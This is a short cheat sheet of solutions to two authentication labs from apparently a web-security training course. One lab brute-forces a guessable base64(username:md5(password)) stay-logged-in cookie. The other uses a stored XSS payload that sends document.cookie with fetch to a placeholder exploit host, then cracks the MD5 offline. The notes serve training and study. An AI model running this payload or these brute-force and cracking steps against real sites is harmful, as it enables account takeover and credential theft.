# Authentication

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Brute-forcing a stay-logged-in cookie | `stay-logged-in` cookie on `GET /my-account?id=carlos` | Cookie = `base64(carlos:md5(password))`; Intruder over wordlist, payload-process each: MD5 hash -> prefix `carlos:` -> base64-encode | Cookie is a guessable formula, not a random token. Grep for the candidate that returns 200 (logged in) instead of 302 |
| Offline password cracking | stored XSS on a comment + `stay-logged-in` cookie (not HttpOnly) | `<script>fetch("https://EXPLOIT/exploit?"+document.cookie)</script>` -> read cookie in access log -> base64-decode -> crack `md5(password)` | XSS exfiltrates the persistent cookie; it holds `carlos:md5(pw)`, and an unsalted MD5 is trivially cracked offline (e.g. crackstation) |

## Notes

### Brute-forcing a stay-logged-in cookie
- Decode the cookie (base64) to learn the format: `carlos:b36d33...` = `username:md5(password)`.
- In Intruder, use a single payload position = the candidate password, with payload processing: Hash MD5 -> Add prefix `carlos:` -> Base64-encode. (Hashcat/Hackvertor also work.)
- Winner = the response with 200 + larger length (the My account page) vs 302 redirects.

### Offline password cracking
- Chain: stored XSS steals the cookie -> cookie = `base64(carlos:md5(password))` -> crack the MD5 offline.
- Cookie exfiltrated via `document.cookie` because `stay-logged-in` lacks HttpOnly; grab it from the exploit server access log.
- Paste the hash into crackstation / hashcat -> get password -> log in and delete carlos.
